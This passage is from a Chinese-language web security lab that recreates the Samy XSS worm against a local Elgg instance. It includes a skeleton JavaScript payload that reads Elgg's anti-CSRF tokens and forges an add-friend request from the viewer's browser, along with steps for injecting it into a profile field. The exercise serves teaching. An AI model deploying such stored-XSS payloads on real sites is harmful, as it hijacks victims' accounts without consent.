任务 4 到 6 重现 2005 年在 MySpace 上传播的 Samy 蠕虫。这里，Samy 个人资料里的脚本从查看者自己的浏览器伪造 HTTP 请求，不需要攻击者插手（[注入的脚本能做什么](#concepts-what-an-injected-script-can-do)）。这个请求把 Samy（用户名 `samy`）加为查看者的好友。这个脚本自己不传播；任务 6 会让它自我传播。

1. 弄清楚用户加好友时 Elgg 收到什么。打开 Firefox 开发者工具里的 Network 工具（见准备任务），加一个好友，读一读这个请求：它的 URL 和全部参数。
2. 写一个脚本，从查看者的浏览器发出同样的请求。可以从这个框架开始：

   ```html
   <script type="text/javascript">
   window.onload = function () {
     var Ajax=null;

     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;          // ①
     var token="&__elgg_token="+elgg.security.token.__elgg_token; // ②

     //Construct the HTTP request to add Samy as a friend.
     var sendurl=...;  //FILL IN

     //Create and send Ajax request to add friend
     Ajax=new XMLHttpRequest();
     Ajax.open("GET", sendurl, true);
     Ajax.send();
   }
   </script>
   ```

3. 把你的脚本放进 Samy 个人资料的“About Me”字段。这个字段有两种编辑模式：默认的 Editor 模式会给你输入的内容加上 HTML 代码，Text 模式不会。所以先切换到 Text 模式：点字段右上方的“Edit HTML”。

> **Questions:**
>
> - **思考题 1：** 第 ① 行和第 ② 行是做什么的？为什么需要它们？
> - **思考题 2：** 如果 Elgg 的“About Me”字段只有 Editor 模式，没有 Text 模式，你还能成功发起攻击吗？

> **Check:** 检查先把 Samy 从 Alice 的好友里删掉，再在你 Firefox 的隐藏标签页里以 Alice 登录，打开 Samy 的个人资料。之后 Samy 成了 Alice 的好友，并且是那次访问加的，就通过。检查运行时不要使用 Elgg：如果这期间有别人用了它，检查就无法判断自己的访问做了什么，会失败。
